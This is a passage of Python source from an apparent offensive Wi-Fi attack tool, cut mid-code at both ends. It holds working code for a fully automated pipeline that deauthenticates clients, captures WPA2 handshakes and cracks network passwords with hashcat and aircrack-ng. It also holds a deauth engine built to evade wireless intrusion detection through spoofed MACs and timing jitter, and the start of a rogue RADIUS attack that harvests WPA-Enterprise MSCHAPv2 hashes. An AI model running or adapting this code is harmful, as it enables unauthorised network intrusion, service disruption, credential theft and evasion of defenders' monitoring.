                            (p[Dot11].addr2 or "").lower())]
        bssid_seen = any(
            bl in ((p[Dot11].addr1 or "").lower(),
                   (p[Dot11].addr2 or "").lower(),
                   (p[Dot11].addr3 or "").lower())
            for p in pkts if p.haslayer(Dot11)
        )
        if not bssid_seen:
            return False, f"BSSID {bssid} not found in capture"
        ep = len(eapol)
        if ep == 0:
            return False, "No EAPOL packets for this BSSID"
        if ep < 2:
            return False, f"Only {ep} EAPOL packet — need ≥2"
        return True, f"{ep} EAPOL packets, {len(pkts)} total — ready to crack"
    except Exception:
        pass
    out = run(f'aircrack-ng -b "{bssid}" "{capfile}" 2>&1').stdout.lower()
    if "no eapol" in out or "unable to process" in out:
        return False, "aircrack-ng: no valid EAPOL data"
    return True, "aircrack-ng found EAPOL data"

def validate_menu(target):
    bssid   = target["bssid"]
    capfile = cap_path(target["ssid"], bssid)
    clear()
    print(f"\n  ╔══════════════════════════════════════════════╗")
    print(f"  ║        HANDSHAKE VALIDATOR                   ║")
    print(f"  ╚══════════════════════════════════════════════╝\n")
    if not os.path.exists(capfile):
        caps = ([f for f in os.listdir(CAPTURE_DIR) if f.endswith(".cap")]
                if os.path.exists(CAPTURE_DIR) else [])
        if caps:
            for i, c in enumerate(caps):
                print(f"  [{i}] {c}")
            idx = safe_int(f"\n  Choose: ", default=-1)
            if 0 <= idx < len(caps):
                capfile = f"{CAPTURE_DIR}/{caps[idx]}"
                b2 = safe_input("  BSSID: ").strip()
                if b2:
                    bssid = b2
            else:
                press_enter(); return
        else:
            print("  [!] No cap files found."); press_enter(); return

    print(f"  [*] Validating {capfile}...\n")
    valid, reason = validate_capture(capfile, bssid)
    if valid:
        print(f"  ╔══════════════════════════════════════════════╗")
        print(f"  ║  [✓] VALID — READY TO CRACK                  ║")
        print(f"  ╚══════════════════════════════════════════════╝")
        print(f"\n  {reason}\n")
    else:
        print(f"  ╔══════════════════════════════════════════════╗")
        print(f"  ║  [✗] INVALID OR INCOMPLETE                   ║")
        print(f"  ╚══════════════════════════════════════════════╝")
        print(f"\n  Reason: {reason}")
        print(f"\n  Try: re-capture, ensure a client is connected, or use PMKID.\n")
    press_enter()

# ══════════════════════════════════════════════════════════════════════════════
#  CRACK
# ══════════════════════════════════════════════════════════════════════════════


# ══════════════════════════════════════════════════════════════════════════════
#  AUTOMATION ENGINE  v3.0
#  Zero-prompt, fully automated WPA2/PMKID cracking pipeline.
#
#  AutoCracker:   cap/hc22000 → hcxpcapngtool convert → hashcat stages →
#                 aircrack fallback → result saved
#  AutoAttack:    full pipeline: lock channel → deauth → capture → crack
#  CrackExisting: scan CAPTURE_DIR → parse BSSID/SSID from filename →
#                 show cap list with metadata → auto-crack selected
# ══════════════════════════════════════════════════════════════════════════════

import shutil as _shutil

_CRACK_RESULTS_DIR = "/tmp/wifi_captures/results"
_CRACK_LOG_DIR     = "/tmp/wifi_captures/logs"

# ── GPU/hashcat detection (cached) ───────────────────────────────────────────

_HW_CACHE = {}

def _detect_hw():
    global _HW_CACHE
    if _HW_CACHE:
        return _HW_CACHE
    has_hashcat   = bool(_shutil.which("hashcat"))
    has_aircrack  = bool(_shutil.which("aircrack-ng"))
    has_hcxtools  = bool(_shutil.which("hcxpcapngtool"))
    has_john      = bool(_shutil.which("john"))
    gpu_list      = []
    if run("nvidia-smi --query-gpu=name --format=csv,noheader 2>/dev/null").returncode == 0:
        for ln in run("nvidia-smi --query-gpu=name --format=csv,noheader").stdout.splitlines():
            if ln.strip():
                gpu_list.append(("NVIDIA", ln.strip()))
    try:
        r = run("clinfo 2>/dev/null | grep -i 'device name' | head -3")
        for ln in r.stdout.splitlines():
            if "Intel" in ln and "Graphics" in ln:
                gpu_list.append(("Intel", ln.split(":")[-1].strip()))
    except Exception:
        pass
    hashcat_dev = "-D 1" if gpu_list else "-D 2"
    cpu_count   = os.cpu_count() or 1
    rules_dir   = ""
    for d in ["/usr/share/hashcat/rules", "/usr/local/share/hashcat/rules",
              "/opt/hashcat/rules"]:
        if os.path.isdir(d):
            rules_dir = d
            break
    _HW_CACHE = {
        "hashcat": has_hashcat, "aircrack": has_aircrack,
        "hcxtools": has_hcxtools, "john": has_john,
        "gpu": gpu_list, "device": hashcat_dev,
        "cpus": cpu_count, "rules": rules_dir,
    }
    return _HW_CACHE


def _hw_summary(hw: dict) -> str:
    gpu_str = " | ".join(f"{v}:{n}" for v, n in hw["gpu"]) if hw["gpu"] else "None (CPU mode)"
    lines = [
        f"  GPU      : {gpu_str}",
        f"  CPU cores: {hw['cpus']}",
        f"  hashcat  : {'✓' if hw['hashcat'] else '✗'}",
        f"  aircrack : {'✓' if hw['aircrack'] else '✗'}",
        f"  hcxtools : {'✓' if hw['hcxtools'] else '✗  (sudo pacman -S hcxtools)'}",
        f"  rules dir: {hw['rules'] or 'not found'}",
    ]
    return "\n".join(lines)


def _convert_cap(capfile: str, hw: dict) -> str:
    """
    Convert .cap → .hc22000 using hcxpcapngtool.
    Returns path to converted file, or original if conversion impossible.
    Falls back to .22000 if hcxtools unavailable.
    """
    if not capfile.endswith(".cap"):
        return capfile
    out = capfile.replace(".cap", ".hc22000")
    if os.path.exists(out) and os.path.getsize(out) > 0:
        return out   # already converted
    if not hw["hcxtools"]:
        return capfile  # use cap directly with aircrack
    r = run(f'hcxpcapngtool -o "{out}" "{capfile}" 2>&1')
    if os.path.exists(out) and os.path.getsize(out) > 0:
        return out
    return capfile


def _run_hashcat_stage(hash_file: str, mode: int, extra: str,
                       hw: dict, potfile: str, label: str) -> str:
    """
    Run one hashcat attack stage. Returns cracked password or "".
    Prints live status lines.
    """
    if not hw["hashcat"]:
        return ""
    cpus = max(1, hw["cpus"] - 1)
    cmd  = " ".join([
        f"hashcat -m {mode}",
        f'--potfile-path="{potfile}"',
        "--status --status-timer=10",
        hw["device"],
        "-w 3 --quiet",
        str(extra),
        f'"{hash_file}"',
    ])
    print(f"\n  \033[2m[{label}]\033[0m {cmd[:80]}...")
    proc = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE,
                            stderr=subprocess.STDOUT, text=True, bufsize=1)
    try:
        for ln in proc.stdout:
            ln = ln.strip()
            if ln:
                print(f"  \033[2m{ln[:100]}\033[0m")
        proc.wait(timeout=10)
    except Exception:
        try: proc.terminate()
        except Exception: pass
    # Read potfile for result
    if os.path.exists(potfile):
        try:
            with open(potfile) as f:
                for ln in f:
                    ln = ln.strip()
                    if ":" in ln:
                        parts = ln.rsplit(":", 1)
                        if len(parts) == 2 and parts[1]:
                            return parts[1]
        except Exception:
            pass
    return ""


def _run_aircrack(capfile: str, bssid: str, wordlist: str) -> str:
    """Run aircrack-ng. Returns password or ""."""
    if not _shutil.which("aircrack-ng"):
        return ""
    if not os.path.exists(wordlist):
        return ""
    cmd = f'aircrack-ng -b "{bssid}" -w "{wordlist}" "{capfile}" 2>&1'
    pw = ""
    proc = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE,
                            stderr=subprocess.STDOUT, text=True, bufsize=1)
    try:
        for ln in proc.stdout:
            ln = ln.strip()
            if ln:
                print(f"  \033[2m{ln[:100]}\033[0m")
            if "KEY FOUND" in ln:
                m = re.search(r'\[\s*(.+?)\s*\]', ln)
                if m:
                    pw = m.group(1)
        proc.wait(timeout=10)
    except Exception:
        try: proc.terminate()
        except Exception: pass
    return pw


def _save_crack_result(ssid: str, bssid: str, password: str,
                       capfile: str, stage: str, elapsed: float):
    """Save cracked password to results dir and display victory banner."""
    ensure_dir(_CRACK_RESULTS_DIR)
    ts   = datetime.now().strftime("%Y%m%d_%H%M%S")
    path = f"{_CRACK_RESULTS_DIR}/CRACKED_{ts}.txt"
    with open(path, "w") as f:
        f.write(f"SSID    : {ssid}\n")
        f.write(f"BSSID   : {bssid}\n")
        f.write(f"PASSWORD: {password}\n")
        f.write(f"CAPTURE : {capfile}\n")
        f.write(f"STAGE   : {stage}\n")
        f.write(f"TIME    : {elapsed:.1f}s\n")
        f.write(f"DATE    : {datetime.now()}\n")
    clear()
    print(f"""
\033[1;32m
  ╔══════════════════════════════════════════════════════════════╗
  ║   ★  PASSWORD CRACKED!                                      ║
  ╚══════════════════════════════════════════════════════════════╝\033[0m

  SSID     : \033[1;36m{ssid}\033[0m
  BSSID    : {bssid}
  PASSWORD : \033[1;31m{password}\033[0m
  Method   : {stage}
  Time     : {elapsed:.1f}s
  Saved    : {path}
""")


# ─────────────────────────────────────────────────────────────────────────────
# AutoCracker — fully automated multi-stage pipeline
# ─────────────────────────────────────────────────────────────────────────────

def crack_handshake(capfile: str, bssid: str, ssid: str,
                    wordlist: str = None, skip_prompt: bool = False):
    """
    Fully automated WPA2 crack pipeline.
    Stages: hcx-convert → hashcat-wordlist → hashcat-rules → hashcat-combinator
            → hashcat-masks → aircrack-fallback
    All inputs (bssid, ssid, capfile) already known — zero prompts.
    """
    clear()
    hw       = _detect_hw()
    wordlist = wordlist or DEFAULT_WORDLIST
    ensure_dir(_CRACK_LOG_DIR)
    ensure_dir(_CRACK_RESULTS_DIR)

    # Header
    print(f"\n  \033[1;36m╔══════════════════════════════════════════════════════════════╗")
    print(f"  ║   AUTO CRACK PIPELINE  v3.0                                  ║")
    print(f"  ╚══════════════════════════════════════════════════════════════╝\033[0m\n")
    print(f"  SSID    : \033[1;36m{ssid}\033[0m")
    print(f"  BSSID   : {bssid}")
    print(f"  Capture : {capfile}")
    print(f"  Wordlist: {wordlist}")
    print(f"\n{_hw_summary(hw)}\n")

    if not os.path.exists(capfile):
        print(f"  \033[1;31m[!] Capture file not found: {capfile}\033[0m")
        press_enter(); return

    # Wordlist check — non-fatal
    if not os.path.exists(wordlist):
        print(f"  \033[1;33m[!] Wordlist not found: {wordlist}\033[0m")
        print(f"  Continuing with hashcat mask/brute stages only.")

    t_start = time.time()

    # ── Phase 0: Convert .cap → .hc22000 ─────────────────────────────────────
    print(f"  \033[2m[Phase 0] Converting capture to hashcat format...\033[0m")
    work_file = _convert_cap(capfile, hw)
    hash_mode = 22000
    print(f"  Work file: {work_file}")

    potfile = f"{_CRACK_LOG_DIR}/{os.path.basename(capfile)}.pot"

    # ── Phase 1: Hashcat straight wordlist ────────────────────────────────────
    if hw["hashcat"] and os.path.exists(wordlist):
        print(f"\n  \033[1;36m[Phase 1/6] Straight wordlist attack\033[0m")
        wc = run(f"wc -l < \"{wordlist}\"").stdout.strip()
        print(f"  Words: {wc}")
        pw = _run_hashcat_stage(
            work_file, hash_mode, f'"{wordlist}"',
            hw, potfile, "Wordlist"
        )
        if pw:
            _save_crack_result(ssid, bssid, pw, capfile, "Wordlist", time.time()-t_start)
            press_enter(); return

    # ── Phase 2: Hashcat rule-based ───────────────────────────────────────────
    if hw["hashcat"] and hw["rules"] and os.path.exists(wordlist):
        for rule_name in ["best64.rule", "d3ad0ne.rule", "dive.rule", "rockyou-30000.rule"]:
            rp = os.path.join(hw["rules"], rule_name)
            if not os.path.exists(rp):
                continue
            print(f"\n  \033[1;36m[Phase 2/6] Rule attack [{rule_name}]\033[0m")
            pw = _run_hashcat_stage(
                work_file, hash_mode, f'-r "{rp}" "{wordlist}"',
                hw, potfile, f"Rules:{rule_name}"
            )
            if pw:
                _save_crack_result(ssid, bssid, pw, capfile,
                                   f"Rules:{rule_name}", time.time()-t_start)
                press_enter(); return

    # ── Phase 3: Hashcat combinator ───────────────────────────────────────────
    if hw["hashcat"] and os.path.exists(wordlist):
        mini = f"{_CRACK_LOG_DIR}/mini_{os.getpid()}.txt"
        run(f'head -5000 "{wordlist}" > "{mini}" 2>/dev/null')
        if os.path.exists(mini) and os.path.getsize(mini) > 0:
            print(f"\n  \033[1;36m[Phase 3/6] Combinator attack (top-5000 × top-5000)\033[0m")
            pw = _run_hashcat_stage(
                work_file, hash_mode, f'-a 1 "{mini}" "{mini}"',
                hw, potfile, "Combinator"
            )
            if pw:
                _save_crack_result(ssid, bssid, pw, capfile,
                                   "Combinator", time.time()-t_start)
                press_enter(); return
            try: os.unlink(mini)
            except Exception: pass

    # ── Phase 4: Hashcat PRINCE/hybrid ───────────────────────────────────────
    if hw["hashcat"] and os.path.exists(wordlist):
        print(f"\n  \033[1;36m[Phase 4/6] Hybrid wordlist+mask\033[0m")
        for mask in ["?d?d?d?d", "?d?d?d?d?d?d", "!?u?l?l?l?l?l?l!?d?d?d?d"]:
            pw = _run_hashcat_stage(
                work_file, hash_mode, f'-a 6 "{wordlist}" {mask}',
                hw, potfile, f"Hybrid:{mask}"
            )
            if pw:
                _save_crack_result(ssid, bssid, pw, capfile,
                                   f"Hybrid:{mask}", time.time()-t_start)
                press_enter(); return

    # ── Phase 5: Hashcat mask (pure brute patterns) ───────────────────────────
    if hw["hashcat"]:
        print(f"\n  \033[1;36m[Phase 5/6] Mask attack (common patterns)\033[0m")
        masks = [
            ("8-digit",   "?d?d?d?d?d?d?d?d"),
            ("10-digit",  "?d?d?d?d?d?d?d?d?d?d"),
            ("8-lower",   "?l?l?l?l?l?l?l?l"),
            ("Cap+7low",  "?u?l?l?l?l?l?l?l"),
            ("8-alnum",   "?a?a?a?a?a?a?a?a"),
        ]
        for name, mask in masks:
            pw = _run_hashcat_stage(
                work_file, hash_mode, f"-a 3 {mask}",
                hw, potfile, f"Mask:{name}"
            )
            if pw:
                _save_crack_result(ssid, bssid, pw, capfile,
                                   f"Mask:{name}", time.time()-t_start)
                press_enter(); return

    # ── Phase 6: Aircrack-ng fallback ─────────────────────────────────────────
    print(f"\n  \033[1;36m[Phase 6/6] Aircrack-ng fallback\033[0m")
    if os.path.exists(wordlist):
        pw = _run_aircrack(capfile, bssid, wordlist)
        if pw:
            _save_crack_result(ssid, bssid, pw, capfile,
                               "Aircrack-ng", time.time()-t_start)
            press_enter(); return

    # ── All phases exhausted ──────────────────────────────────────────────────
    elapsed = time.time() - t_start
    print(f"\n  \033[1;33m[✗] Password not found in {elapsed:.0f}s across all stages.\033[0m")
    print(f"\n  Recommendations:")
    print(f"    • Use a larger wordlist (weakpass_2a, hashes.org top-1M)")
    print(f"    • hashcat -m 22000 -a 3 \"{work_file}\" ?a?a?a?a?a?a?a?a")
    print(f"    • hashcat -m 22000 -a 0 --increment \"{work_file}\" {wordlist}")
    press_enter()


# ─────────────────────────────────────────────────────────────────────────────
# CrackExisting — scan caps dir, parse metadata from filename, auto-crack
# ─────────────────────────────────────────────────────────────────────────────

def crack_existing_menu():
    """
    Fully automated: scan CAPTURE_DIR, parse SSID+BSSID from filename,
    validate each cap, show rich table, crack selected with zero prompts.
    """
    clear()
    hw = _detect_hw()
    print(f"\n  \033[1;36m╔══════════════════════════════════════════════════════════════╗")
    print(f"  ║   CRACK EXISTING CAPTURE — AUTO                              ║")
    print(f"  ╚══════════════════════════════════════════════════════════════╝\033[0m\n")
    print(_hw_summary(hw))
    print()

    # ── Scan for all cap/hc22000 files ───────────────────────────────────────
    ensure_dir(CAPTURE_DIR)
    all_files = []
    for root, _, files in os.walk(CAPTURE_DIR):
        for fname in sorted(files):
            if fname.endswith((".cap", ".hc22000", ".22000")):
                all_files.append(os.path.join(root, fname))

    if not all_files:
        print(f"  \033[1;33m[!] No capture files found in {CAPTURE_DIR}\033[0m")
        custom = safe_input("  Enter full path manually (or Enter to cancel): ").strip()
        if custom and os.path.exists(custom):
            all_files = [custom]
        else:
            press_enter(); return

    # ── Parse metadata from filename ─────────────────────────────────────────
    # filename format: SSID_BSSID.cap where BSSID = 12 hex chars (no colons)
    def parse_cap_meta(filepath: str) -> dict:
        fname = os.path.basename(filepath)
        stem  = re.sub(r"\.(cap|hc22000|22000)$", "", fname, flags=re.I)
        # Try to extract BSSID: 12 consecutive hex chars at end of stem
        m = re.search(r"_([0-9A-Fa-f]{12})$", stem)
        if m:
            raw  = m.group(1).lower()
            bssid = ":".join(raw[i:i+2] for i in range(0, 12, 2))
            ssid  = stem[:-(len(m.group(0)))].replace("_", " ").strip()
        else:
            bssid = "?"
            ssid  = stem

        sz     = os.path.getsize(filepath)
        mtime  = datetime.fromtimestamp(os.path.getmtime(filepath)).strftime("%m-%d %H:%M")
        # Quick EAPOL count (only for .cap)
        eapol_n = 0
        if filepath.endswith(".cap"):
            try:
                r = run(f'aircrack-ng "{filepath}" 2>&1 | grep -c "EAPOL"')
                eapol_n = int(r.stdout.strip()) if r.stdout.strip().isdigit() else 0
            except Exception:
                pass

        return {
            "path":   filepath,
            "fname":  fname,
            "ssid":   ssid or "?",
            "bssid":  bssid,
            "size":   sz,
            "mtime":  mtime,
            "eapol":  eapol_n,
        }

    caps = [parse_cap_meta(f) for f in all_files]

    # ── Display table ─────────────────────────────────────────────────────────
    print(f"  Found {len(caps)} capture file(s):\n")
    print(f"  {'#':<4} {'SSID':<26} {'BSSID':<20} {'SIZE':>8}  {'DATE':<14} FILE")
    print(f"  {'─'*90}")
    for i, c in enumerate(caps):
        sz_str = f"{c['size']//1024}KB" if c["size"] < 1048576 else f"{c['size']//1048576}MB"
        print(f"  [{i:<2}] {c['ssid'][:25]:<26} {c['bssid']:<20} {sz_str:>8}  "
              f"{c['mtime']:<14} {c['fname']}")

    print()
    sel = safe_input(f"  Select [0-{len(caps)-1}], comma-sep for multiple, A=all: ").strip().upper()

    if sel == "A":
        selected = caps
    else:
        try:
            indices  = [int(x.strip()) for x in sel.split(",") if x.strip().isdigit()]
            selected = [caps[i] for i in indices if 0 <= i < len(caps)]
        except Exception:
            print("  Invalid selection."); press_enter(); return

    if not selected:
        press_enter(); return

    # ── Wordlist selection — one prompt, applies to all ───────────────────────
    wl_input = safe_input(f"\n  Wordlist [{DEFAULT_WORDLIST}]: ").strip()
    wordlist  = wl_input if wl_input and os.path.exists(wl_input) else DEFAULT_WORDLIST

    # ── Crack each selected file ──────────────────────────────────────────────
    for i, cap in enumerate(selected):
        if len(selected) > 1:
            print(f"\n  \033[2m[{i+1}/{len(selected)}] {cap['ssid']} ({cap['bssid']})\033[0m")
        crack_handshake(cap["path"], cap["bssid"], cap["ssid"], wordlist, skip_prompt=True)


# ─────────────────────────────────────────────────────────────────────────────
# Full Auto Attack — one button: clients → deauth → capture → crack
# ─────────────────────────────────────────────────────────────────────────────

def full_auto_attack(iface: str, target: dict):
    """
    Complete end-to-end automated attack:
      1. Lock channel to target
      2. Run live client scanner 10s to find clients
      3. Capture handshake (deauth + EAPOL sniff, 90s timeout)
      4. Validate capture
      5. Auto-crack via pipeline
    Zero prompts after launch confirmation.
    """
    bssid   = target["bssid"]
    ssid    = target["ssid"]
    channel = target["channel"]
    capfile = cap_path(ssid, bssid)

    clear()
    print(f"\n  \033[1;36m╔══════════════════════════════════════════════════════════════╗")
    print(f"  ║   FULL AUTO ATTACK  — End-to-End Zero Prompt                 ║")
    print(f"  ╚══════════════════════════════════════════════════════════════╝\033[0m\n")
    print(f"  Target  : \033[1;36m{ssid}\033[0m")
    print(f"  BSSID   : {bssid}")
    print(f"  Channel : {channel}")
    print(f"\n  Pipeline:")
    print(f"    Step 1 → Lock channel {channel}")
    print(f"    Step 2 → Discover clients (15s passive)")
    print(f"    Step 3 → Deauth + EAPOL capture (90s)")
    print(f"    Step 4 → Validate handshake")
    print(f"    Step 5 → Multi-stage crack pipeline")
    print()

    wl_input = safe_input(f"  Wordlist [{DEFAULT_WORDLIST}]: ").strip()
    wordlist  = wl_input if wl_input and os.path.exists(wl_input) else DEFAULT_WORDLIST

    if safe_input("\n  Launch full auto attack? [y/N]: ").strip().lower() != "y":
        return

    t_total = time.time()

    # ── Step 1: Lock channel ──────────────────────────────────────────────────
    print(f"\n  \033[2m[Step 1] Locking to channel {channel}...\033[0m")
    set_channel(iface, channel)
    time.sleep(0.8)
    print(f"  \033[1;32m[✓] Channel locked\033[0m")

    # ── Step 2: Passive client discovery ─────────────────────────────────────
    print(f"\n  \033[2m[Step 2] Discovering clients (15s)...\033[0m")
    disco_stop = threading.Event()
    disco_lock = threading.Lock()
    found_clients = set()

    def disco_pkt(pkt):
        if not pkt.haslayer(Dot11):
            return
        bl = bssid.lower()
        a1 = (pkt[Dot11].addr1 or "").lower()
        a2 = (pkt[Dot11].addr2 or "").lower()
        a3 = (pkt[Dot11].addr3 or "").lower()
        for addr in [a1, a2]:
            if (bl in [a1, a2, a3] and addr and
                    addr != "ff:ff:ff:ff:ff:ff" and addr != bl):
                with disco_lock:
                    found_clients.add(addr)

    threading.Thread(
        target=lambda: sniff(iface=iface, prn=disco_pkt, store=False,
                             stop_filter=lambda _: disco_stop.is_set()),
        daemon=True
    ).start()

    for i in range(15):
        with disco_lock:
            n = len(found_clients)
        print(f"\r  Passive discovery: {i+1}/15s  clients={n}   ",
              end="", flush=True)
        time.sleep(1)
    disco_stop.set()
    time.sleep(0.3)

    with disco_lock:
        disc_list = list(found_clients)
    # Merge with existing knowledge
    known = list(clients.get(bssid, set()))
    all_clients = list(set(disc_list + known))
    print(f"\n  \033[1;32m[✓] Clients found: {len(all_clients)}\033[0m")
    for c in all_clients[:8]:
        print(f"      {c}")

    # ── Step 3: Capture handshake ─────────────────────────────────────────────
    print(f"\n  \033[2m[Step 3] Capturing WPA handshake (90s timeout)...\033[0m")
    ensure_dir(CAPTURE_DIR)

    all_pkts   = []
    eapol_pkts = []
    hs_done    = threading.Event()
    pkt_lock   = threading.Lock()
    sniff_stop = threading.Event()
    deauth_stop = threading.Event()

    def on_pkt(pkt):
        if not pkt.haslayer(Dot11):
            return
        a1 = (pkt[Dot11].addr1 or "").lower()
        a2 = (pkt[Dot11].addr2 or "").lower()
        a3 = (pkt[Dot11].addr3 or "").lower()
        bl = bssid.lower()
        with pkt_lock:
            if bl in (a1, a2, a3):
                all_pkts.append(pkt)
            if pkt.haslayer(EAPOL) and bl in (a1, a2):
                if pkt not in eapol_pkts:
                    eapol_pkts.append(pkt)
                    n = len(eapol_pkts)
                    print(f"\r  \033[1;32m[★] EAPOL #{n}/4 captured!\033[0m          ",
                          end="", flush=True)
                    if n >= 4:
                        hs_done.set()

    def deauth_loop():
        burst = 0
        while not deauth_stop.is_set() and not hs_done.is_set():
            burst += 1
            send_deauth_burst(iface, bssid, "ff:ff:ff:ff:ff:ff")
            for c in all_clients:
                if deauth_stop.is_set() or hs_done.is_set():
                    break
                send_deauth_burst(iface, bssid, c)
                send_deauth_burst(iface, c, bssid)
            print(f"\r  Deauth burst #{burst} | EAPOL: {len(eapol_pkts)}/4       ",
                  end="", flush=True)
            time.sleep(2)

    threading.Thread(
        target=lambda: sniff(iface=iface, prn=on_pkt, store=False,
                             stop_filter=lambda _: sniff_stop.is_set()),
        daemon=True
    ).start()
    threading.Thread(target=deauth_loop, daemon=True).start()

    try:
        hs_done.wait(timeout=90)
    except KeyboardInterrupt:
        pass
    finally:
        deauth_stop.set()
        sniff_stop.set()
        time.sleep(1)

    with pkt_lock:
        ep_count  = len(eapol_pkts)
        seen      = set()
        save_pkts = []
        for p in all_pkts:
            if id(p) not in seen:
                seen.add(id(p))
                save_pkts.append(p)

    print()
    if ep_count < 2:
        print(f"  \033[1;31m[✗] Only {ep_count} EAPOL packet(s) captured. Need ≥2.\033[0m")
        print(f"  Make sure a client is actively connected to the AP.")
        press_enter(); return

    wrpcap(capfile, save_pkts)
    print(f"  \033[1;32m[✓] Handshake captured ({ep_count} EAPOL, {len(save_pkts)} total pkts)\033[0m")
    print(f"  Saved: {capfile}")
    with lock:
        handshakes.add(bssid)

    # ── Step 4: Validate ──────────────────────────────────────────────────────
    print(f"\n  \033[2m[Step 4] Validating capture...\033[0m")
    valid, reason = validate_capture(capfile, bssid)
    col = "\033[1;32m" if valid else "\033[1;33m"
    print(f"  {col}[{'✓' if valid else '!'}] {reason}\033[0m")
    if not valid:
        print(f"  \033[1;33m[!] Capture may be incomplete. Attempting crack anyway.\033[0m")

    # ── Step 5: Crack pipeline ────────────────────────────────────────────────
    print(f"\n  \033[2m[Step 5] Launching multi-stage crack pipeline...\033[0m")
    time.sleep(1)
    crack_handshake(capfile, bssid, ssid, wordlist, skip_prompt=True)

    elapsed = time.time() - t_total
    print(f"\n  Total time: {elapsed:.0f}s")

# crack_handshake: replaced by AutoEngine above

# crack_existing_menu: replaced by AutoEngine above

# ══════════════════════════════════════════════════════════════════════════════
#  FEATURE: IDS EVASION DEAUTH
#  Identical in effect to a normal deauth attack but specifically engineered
#  to evade Wireless Intrusion Detection Systems (WIDS).
#
#  Techniques applied:
#   • Randomised source MAC per burst — no consistent attacker fingerprint
#   • Jittered inter-burst timing — breaks threshold-based rate detectors
#   • Randomised sequence numbers — defeats seq-number anomaly detection
#   • Reason code rotation — avoids static reason-code signatures
#   • Spread across multiple reason codes used by real drivers (1,2,3,4,6,7,8)
#   • Randomised burst size (2–8 frames) — no fixed packet-count pattern
# ══════════════════════════════════════════════════════════════════════════════

IDS_REASON_POOL = [1, 2, 3, 4, 6, 7, 8]   # reason codes real drivers use

def ids_evasion_deauth(iface, target):
    bssid   = target["bssid"]
    ssid    = target["ssid"]
    channel = target["channel"]

    clear()
    print(f"\n  ╔══════════════════════════════════════════════╗")
    print(f"  ║     IDS-EVASION DEAUTH ENGINE                ║")
    print(f"  ╚══════════════════════════════════════════════╝\n")
    print(f"  Target  : {ssid}  ({bssid})")
    print(f"  Channel : {channel}\n")
    print(f"  Evasion techniques active:")
    print(f"    ✓ Per-burst randomised source MAC")
    print(f"    ✓ Jittered timing (no fixed interval)")
    print(f"    ✓ Randomised 802.11 sequence numbers")
    print(f"    ✓ Reason code rotation across {len(IDS_REASON_POOL)} codes")
    print(f"    ✓ Variable burst size (2–8 frames)\n")

    known_clients = list(clients.get(bssid, []))
    victim = "ff:ff:ff:ff:ff:ff"
    if known_clients:
        print(f"  Known clients detected: {len(known_clients)}")
        print(f"  [1] Broadcast (all clients)")
        print(f"  [2] Target specific client\n")
        mode = safe_input("  Mode [1/2, default=1]: ").strip()
        if mode == "2":
            for i, c in enumerate(known_clients):
                print(f"    [{i}] {c}")
            idx = safe_int("  Choose: ", default=0)
            if 0 <= idx < len(known_clients):
                victim = known_clients[idx]

    duration = safe_int("  Duration seconds (0=infinite, default=60): ", default=60)
    if duration == 0:
        duration = 999_999

    set_channel(iface, channel)
    time.sleep(0.3)

    stop_ids  = threading.Event()
    stats     = {"bursts": 0, "frames": 0, "macs_used": set()}
    stats_lock = threading.Lock()

    def evasion_burst():
        # Fresh random MAC every burst
        octets    = [random.randint(0, 255) for _ in range(6)]
        octets[0] = (octets[0] & 0xFE) | 0x02   # locally administered unicast
        spoof_mac = ":".join(f"{o:02x}" for o in octets)

        reason   = random.choice(IDS_REASON_POOL)
        seq      = random.randint(0, 4095)
        burst_sz = random.randint(2, 8)

        # Build frames with spoofed source
        p_ap2cli = (RadioTap() /
                    Dot11(addr1=victim,  addr2=spoof_mac, addr3=bssid,
                          SC=seq << 4) /
                    Dot11Deauth(reason=reason))
        p_cli2ap = (RadioTap() /
                    Dot11(addr1=bssid,   addr2=spoof_mac, addr3=bssid,
                          SC=(seq + 1) << 4) /
                    Dot11Deauth(reason=reason))

        for _ in range(burst_sz):
            sendp(p_ap2cli, iface=iface, verbose=False)
            sendp(p_cli2ap, iface=iface, verbose=False)

        with stats_lock:
            stats["bursts"]   += 1
            stats["frames"]   += burst_sz * 2
            stats["macs_used"].add(spoof_mac)

    def display_loop():
        while not stop_ids.is_set():
            with stats_lock:
                b = stats["bursts"]
                f = stats["frames"]
                m = len(stats["macs_used"])
            print(f"\r  Bursts:{b:>6}  Frames:{f:>8}  Unique MACs used:{m:>5}  "
                  f"Victim:{victim}   ", end="", flush=True)
            time.sleep(0.5)

    threading.Thread(target=display_loop, daemon=True).start()
    print(f"  [*] Attacking... Ctrl+C to stop\n")

    start = time.time()
    try:
        while time.time() - start < duration:
            if stop_ids.is_set():
                break
            evasion_burst()
            # Jitter: sleep between 80ms and 400ms — no fixed cadence
            time.sleep(random.uniform(0.08, 0.4))
    except KeyboardInterrupt:
        pass
    finally:
        stop_ids.set()

    time.sleep(0.6)
    print(f"\n\n  [✓] IDS-Evasion complete.")
    print(f"  Total bursts : {stats['bursts']}")
    print(f"  Total frames : {stats['frames']}")
    print(f"  Unique MACs  : {len(stats['macs_used'])}")
    press_enter()


# ══════════════════════════════════════════════════════════════════════════════
#  FEATURE: ROGUE RADIUS — WPA-ENTERPRISE ATTACK
#
#  Clones a WPA-Enterprise (802.1X/EAP) target network.
#  Spins up hostapd with a self-signed RADIUS server (hostapd built-in),
#  captures EAP identity, and harvests MSCHAPv2 challenge/response pairs.
#  These can be cracked offline with asleap or hashcat -m 5500.
#
#  Flow:
#    1. Detect if target uses EAP (RSN AKM suite 00-0F-AC:01 = 802.1X)
#    2. Generate self-signed TLS cert for RADIUS
#    3. Write hostapd-wpe style config (hostapd with EAP logging)
#    4. Deauth real AP continuously to push clients to our rogue
#    5. Capture EAP exchanges, log identities + MSCHAPv2 hashes
#    6. Display crackable hashes in asleap / hashcat format
# ══════════════════════════════════════════════════════════════════════════════

ROGUE_DIR = "/tmp/rogue_radius"

def rogue_radius_attack(iface_mon, target):
    bssid   = target["bssid"]
    ssid    = target["ssid"]
    channel = target["channel"]
    enc     = target["enc"]

    clear()
    print(f"\n  ╔══════════════════════════════════════════════╗")
    print(f"  ║     ROGUE RADIUS — WPA-ENTERPRISE ATTACK     ║")
    print(f"  ╚══════════════════════════════════════════════╝\n")
    print(f"  Target  : {ssid}  ({bssid})")
    print(f"  Channel : {channel}")
    print(f"  Enc     : {enc}\n")

    # Dependency checks
    missing = [d for d in ["hostapd", "openssl"] if not check_dep_optional(d)]
    if missing:
        print(f"  [!] Missing deps: {', '.join(missing)}")
        print(f"  [!] sudo pacman -S {' '.join(missing)}")
        press_enter(); return

    # Need second adapter for AP
    all_ifaces = [i.strip() for i in
                  run("iw dev | awk '/Interface/{print $2}'").stdout.splitlines()
                  if i.strip()]
